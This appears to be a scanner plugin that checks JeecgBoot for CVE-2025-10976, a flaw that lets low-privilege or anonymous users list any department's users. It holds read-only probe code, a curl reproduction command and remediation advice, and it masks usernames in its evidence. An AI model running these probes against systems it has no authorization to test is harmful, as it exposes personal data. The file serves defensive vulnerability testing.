# -*- coding: utf-8 -*-
"""CVE-2025-10976：JeecgBoot 部门用户列表越权（/api/getDepartUserList）

漏洞
====
JeecgBoot ≤3.8.2 的 `/api/getDepartUserList` 对 `departId` 缺少归属/权限校验，
低权（甚至未登录）用户可读取任意部门的用户列表（用户名、姓名、头像等）。

安全边界
========
只发 GET 查询，不修改部门/用户数据；未登录被拒时使用 --surface-account 低权账号登录后
再测；没有低权账号判 UNKNOWN。证据只输出条数与脱敏用户名，不输出完整用户数据。
"""

from __future__ import annotations

import json

from common.models import STATUS_CONFIRMED, STATUS_SAFE, STATUS_UNKNOWN, ScanResult, UnknownReason
from core.http import join_url
from core.lowpriv import resolve_surface_account
from lib.colors import no, ok
from lib.jeecg_auth import login_token
from lib.output import emit
from plugins.base import PluginBase

ENDPOINT = "/api/getDepartUserList"
PREFIXES = ("/jeecg-boot", "")
PROBE_PARAMS = {"departId": "1"}
DENIED_HINTS = ("401", "403", "请登录", "未登录", "没有权限", "unauthorized", "forbidden", "token")
USER_KEYS = ("username", "realname", "realName", "avatar", "id", "userName")


def _parse_json(text):
    try:
        return json.loads(text or "")
    except (ValueError, TypeError):
        return None


def _is_denied(resp) -> bool:
    if getattr(resp, "status_code", 0) in (401, 403):
        return True
    body = _parse_json(getattr(resp, "text", ""))
    if isinstance(body, dict) and body.get("code") in (401, 403):
        return True
    text = (getattr(resp, "text", "") or "").lower()
    return any(h in text for h in DENIED_HINTS)


def _user_items(resp):
    """提取用户列表；空列表/非用户结构返回 None（不能凭空列表判越权）。"""
    if getattr(resp, "status_code", 0) != 200:
        return None
    body = _parse_json(getattr(resp, "text", ""))
    if not isinstance(body, dict):
        return None
    code = body.get("code")
    if code not in (0, 200, None):
        return None
    data = body.get("result")
    if data is None:
        data = body.get("data")
    if data is None:
        data = body.get("records")
    if isinstance(data, dict):
        for key in ("records", "list", "rows", "items"):
            if isinstance(data.get(key), list):
                data = data[key]
                break
    if not isinstance(data, list):
        return None
    items = [x for x in data if isinstance(x, dict)]
    if items and any(any(k in x for k in USER_KEYS) for x in items):
        return items
    return None


def _mask_name(value: str) -> str:
    value = str(value or "")
    if len(value) <= 2:
        return value[:1] + "*"
    return value[:2] + "***"


class JeecgDepartUserListAuthzPlugin(PluginBase):
    name = "JeecgBoot 部门用户列表越权"
    cve = "CVE-2025-10976"
    cve_published = "2025-09-25"
    source = "NVD"
    severity = "low"
    category = "vuln"
    affected_versions = "<=3.8.2"
    cvss_vector = "CVSS:3.1/AV:N/AC:H/PR:L/UI:N/S:U/C:L/I:N/A:N"
    compliance = "等保2.0:8.1.3;OWASP:A01:2021"
    vuln_type = "auth"
    description = (
        "JeecgBoot <=3.8.2 的 /api/getDepartUserList 未校验 departId 归属/权限，"
        "低权用户可读取任意部门用户列表（CVE-2025-10976）"
    )
    fix = "升级 JeecgBoot；为 getDepartUserList 补部门归属与权限校验；限制返回字段"
    fix_detail = (
        "【升级方案】升级 JeecgBoot 至 3.8.3+（以厂商公告为准）\n"
        "【代码修复】/api/getDepartUserList 校验当前用户是否有目标 departId 数据权限；\n"
        "  不信任客户端传入的 departId\n"
        "【最小化】只返回必要字段（id/username），不返回手机号/邮箱/头像等\n"
        "【合规】OWASP A01:2021 失效的访问控制；等保 2.0 8.1.3"
    )
    reproduce = (
        "# 低权账号或未登录尝试读取部门用户（只读）：\n"
        'curl -i "http://target/jeecg-boot/api/getDepartUserList?departId=1" \\\n'
        '  -H "X-Access-Token: <低权账号 token>"\n'
        "# 预期（漏洞版）：200 + 用户列表 JSON（username/realname 等）\n"
        "# 预期（修复版）：401/403 或空结果/无权限"
    )

    def verify(self, target, session):
        last_url = join_url(target, ENDPOINT)
        account = resolve_surface_account(session)
        headers = {}
        saw_auth_wall = False

        # 1) 未登录探测
        for prefix in PREFIXES:
            url = join_url(target, f"{prefix}{ENDPOINT}")
            last_url = url
            try:
                resp = session.get(url, params=PROBE_PARAMS)
            except Exception:
                continue
            items = _user_items(resp)
            if items:
                emit(ok("存在 JeecgBoot 部门用户列表越权"))
                return self._hit(url, items, authenticated=False)
            if _is_denied(resp):
                saw_auth_wall = True

        if not saw_auth_wall:
            emit(no("JeecgBoot 部门用户列表越权（未发现接口或未返回用户列表）"))
            return ScanResult(
                kind="info",
                name=self.name,
                status=STATUS_UNKNOWN,
                url=last_url,
                evidence="未发现返回用户列表的 getDepartUserList 响应（可能已修复/路径不同），无法判定",
                unknown_reason=UnknownReason.ENDPOINT_ABSENT.value,
            )

        if not account:
            emit(no("JeecgBoot 部门用户列表越权（缺少低权账号）"))
            return ScanResult(
                kind="info",
                name=self.name,
                status=STATUS_UNKNOWN,
                url=last_url,
                evidence="接口要求登录；未提供 --surface-account 低权账号，无法安全验证越权",
                unknown_reason=UnknownReason.NO_LOWPRIV.value,
            )

        # 2) 低权登录后探测
        token, login_url = login_token(session, target, account[0], account[1])
        if not token:
            emit(no("JeecgBoot 部门用户列表越权（低权登录失败）"))
            return ScanResult(
                kind="info",
                name=self.name,
                status=STATUS_UNKNOWN,
                url=last_url,
                evidence="低权账号登录失败，无法验证部门用户列表越权",
                unknown_reason=UnknownReason.AUTH_WALL.value,
            )
        headers = {"X-Access-Token": token}
        for prefix in PREFIXES:
            url = join_url(target, f"{prefix}{ENDPOINT}")
            last_url = url
            try:
                resp = session.get(url, params=PROBE_PARAMS, headers=headers)
            except Exception:
                continue
            items = _user_items(resp)
            if items:
                emit(ok("存在 JeecgBoot 部门用户列表越权（低权账号）"))
                return self._hit(url, items, authenticated=True)
        emit(no("不存在 JeecgBoot 部门用户列表越权"))
        return ScanResult(
            kind="vuln",
            name=self.name,
            status=STATUS_SAFE,
            url=last_url,
            evidence="低权账号访问 getDepartUserList 未返回用户列表（401/403 或空结果），未发现越权",
        )

    def _hit(self, url: str, items: list, authenticated: bool) -> ScanResult:
        names = []
        for item in items[:5]:
            value = item.get("username") or item.get("realname") or item.get("realName")
            if value:
                names.append(_mask_name(str(value)))
        evidence = f"部门用户列表返回 {len(items)} 条用户"
        if names:
            evidence += f"（脱敏样例：{'、'.join(names[:3])}）"
        evidence += "；使用低权账号可读取" if authenticated else "；未登录即可读取"
        return ScanResult(
            kind="vuln",
            name=self.name,
            severity=self.severity,
            status=STATUS_CONFIRMED,
            url=url,
            evidence=evidence,
            fix=self.fix,
            extra={
                "vuln_type": "auth",
                "plugin_name": "jeecg_depart_userlist_authz",
                "cve": self.cve,
                "authenticated": authenticated,
                "count": len(items),
            },
        )
